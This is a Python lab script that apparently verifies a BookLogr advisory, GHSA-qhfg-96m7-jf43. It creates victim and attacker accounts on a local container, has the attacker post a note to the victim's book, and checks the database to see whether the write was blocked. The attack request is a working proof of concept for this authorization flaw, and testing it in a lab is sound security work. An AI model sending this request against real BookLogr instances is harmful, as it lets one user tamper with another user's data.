"""BookLogr GHSA-qhfg-96m7-jf43: adding a note to another user's book.

    python -I -X utf8 test_notes.py http://127.0.0.1:18201     (1.8.0, expected VULNERABLE)
    python -I -X utf8 test_notes.py http://127.0.0.1:18202     (1.9.0, expected BLOCKED)

Every run registers two new users, so it can be repeated without resetting the app.
The database is only read, through `docker exec` on the lab container that owns the port.
Exit code: 0 when a verdict was reached, 3 when INCONCLUSIVE.
"""

import json
import re
import secrets
import subprocess
import sys
import urllib.error
import urllib.request

BUG = "GHSA-qhfg-96m7-jf43"
DB_READER = """
import json, sqlite3, sys
con = sqlite3.connect("file:/app/instance/books.db?mode=ro", uri=True)
con.row_factory = sqlite3.Row
print(json.dumps([dict(r) for r in con.execute(sys.argv[1], sys.argv[2:])]))
"""


class Inconclusive(Exception):
    pass


def container_for(base):
    """The lab container behind a base URL. Refuses anything that is not this app's lab container."""
    match = re.fullmatch(r"http://127\.0\.0\.1:(\d+)", base)
    if not match:
        sys.exit("base URL must look like http://127.0.0.1:<port>")
    found = subprocess.run(
        ["docker", "ps", "--filter", f"publish={match[1]}", "--format", "{{.Names}}"],
        capture_output=True, text=True, check=True).stdout.split()
    if len(found) != 1 or not found[0].startswith("idorlab-booklogr-"):
        sys.exit(f"port {match[1]} is not a running idorlab-booklogr container: {found}")
    return found[0]


class Lab:
    def __init__(self, base):
        self.base = base
        self.container = container_for(base)
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def call(self, method, path, token=None, body=None):
        headers = {"Content-Type": "application/json"}
        if token:
            headers["Authorization"] = f"Bearer {token}"
        data = None if body is None else json.dumps(body).encode()
        request = urllib.request.Request(self.base + path, data, headers, method=method)
        try:
            with self.opener.open(request, timeout=20) as response:
                status, raw = response.status, response.read()
        except urllib.error.HTTPError as error:
            status, raw = error.code, error.read()
        try:
            return status, json.loads(raw)
        except ValueError:
            return status, raw.decode(errors="replace")

    def db(self, sql, *params):
        result = subprocess.run(
            ["docker", "exec", self.container, "python", "-c", DB_READER, sql, *map(str, params)],
            capture_output=True, text=True)
        if result.returncode:
            raise Inconclusive(f"database read failed: {result.stderr.strip()}")
        return json.loads(result.stdout)

    def new_user(self, role):
        """Register, log in and create a profile through the app's own API."""
        name = f"{role}-{secrets.token_hex(5)}"
        login = {"email": f"{name}@example.test", "password": secrets.token_urlsafe(18)}
        status, body = self.call("POST", "/v1/register", body={**login, "name": name})
        if status != 201:
            raise Inconclusive(f"could not register {role}: {status} {body}")
        status, body = self.call("POST", "/v1/login", body=login)
        if status != 201:
            raise Inconclusive(f"could not log in {role}: {status} {body}")
        token = body["access_token"]
        profile_status, profile = self.call("POST", "/v1/profiles", token, {"display_name": name})
        if profile_status != 200:
            raise Inconclusive(f"could not create profile for {role}: {profile_status} {profile}")
        return body["id"], token

    def new_book(self, token, title):
        """Add a book and return its id, read back through the same user's own list."""
        self.call("POST", "/v1/books", token, {"title": title, "isbn": secrets.token_hex(6)})
        status, body = self.call("GET", "/v1/books", token)
        ids = [b["id"] for b in body["items"] if b["title"] == title] if status == 200 else []
        if len(ids) != 1:
            raise Inconclusive(f"book was not saved: {status} {body}")
        return ids[0]

    def notes_seen_by(self, token, book_id):
        status, body = self.call("GET", f"/v1/books/{book_id}/notes", token)
        if status != 200:
            raise Inconclusive(f"owner cannot read own notes: {status} {body}")
        return [n["content"] for n in body]

    def notes_in_db(self, book_id):
        rows = self.db("SELECT content FROM notes WHERE book_id = ? ORDER BY id", book_id)
        return [r["content"] for r in rows]


def run(lab):
    version = lab.call("GET", "/")[1]["version"]
    print(f"BookLogr {version} at {lab.base} ({lab.container}), {BUG}")

    victim_id, victim = lab.new_user("victim")
    attacker_id, attacker = lab.new_user("attacker")
    if victim_id == attacker_id:
        raise Inconclusive("both logins returned the same user")
    victim_book = lab.new_book(victim, "Victim book")
    attacker_book = lab.new_book(attacker, "Attacker book")
    owner = lab.db("SELECT owner_id FROM books WHERE id = ?", victim_book)[0]["owner_id"]
    if owner != victim_id:
        raise Inconclusive(f"book {victim_book} belongs to user {owner}, not the victim")
    print(f"  setup: victim is user {victim_id} with book {victim_book}; "
          f"attacker is user {attacker_id} with book {attacker_book}")

    # 1. Owner control. The attacker's own book is included to show that the attacker's session
    #    can add notes, so a refusal later is about ownership and not a broken login.
    owner_note = f"owner note {secrets.token_hex(6)}"
    status, _ = lab.call("POST", f"/v1/books/{victim_book}/notes", victim, {"content": owner_note})
    self_note = f"attacker own note {secrets.token_hex(6)}"
    self_status, _ = lab.call(
        "POST", f"/v1/books/{attacker_book}/notes", attacker, {"content": self_note})
    if lab.notes_seen_by(victim, victim_book) != [owner_note]:
        raise Inconclusive(f"owner control failed: HTTP {status}, note not saved")
    if lab.notes_seen_by(attacker, attacker_book) != [self_note]:
        raise Inconclusive(f"attacker cannot add a note to own book: HTTP {self_status}")
    print(f"[1/3] OWNER CONTROL  WORKED      victim noted own book (HTTP {status}); "
          f"attacker noted own book (HTTP {self_status})")

    # 2. Attack.
    seen_before = lab.notes_seen_by(victim, victim_book)
    db_before = lab.notes_in_db(victim_book)
    planted = f"planted note {secrets.token_hex(6)}"
    status, body = lab.call(
        "POST", f"/v1/books/{victim_book}/notes", attacker, {"content": planted})
    db_after = lab.notes_in_db(victim_book)
    seen_after = lab.notes_seen_by(victim, victim_book)

    in_db = planted in db_after
    print(f"[2/3] ATTACK         {'VULNERABLE' if in_db else 'BLOCKED':<11} "
          f"attacker POST /v1/books/{victim_book}/notes -> HTTP {status} {body}")
    print(f"        database notes on book {victim_book} before: {db_before}")
    print(f"        database notes on book {victim_book} after:  {db_after}")

    # 3. State check, through the victim's own session.
    seen = planted in seen_after
    print(f"[3/3] STATE CHECK    {'VULNERABLE' if seen else 'BLOCKED':<11} "
          f"victim's own view of book {victim_book}")
    print(f"        before: {seen_before}")
    print(f"        after:  {seen_after}")

    if in_db != seen:
        raise Inconclusive("the database and the victim's view disagree")
    if not seen and (seen_after != seen_before or db_after != db_before):
        raise Inconclusive("the victim's notes changed in an unexpected way")
    return version, "VULNERABLE" if seen else "BLOCKED"


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    try:
        version, verdict = run(Lab(sys.argv[1].rstrip("/")))
    except (Inconclusive, OSError) as error:
        print(f"VERDICT INCONCLUSIVE {BUG}: {error}")
        sys.exit(3)
    print(f"VERDICT {verdict} {BUG} on BookLogr {version}")


if __name__ == "__main__":
    main()
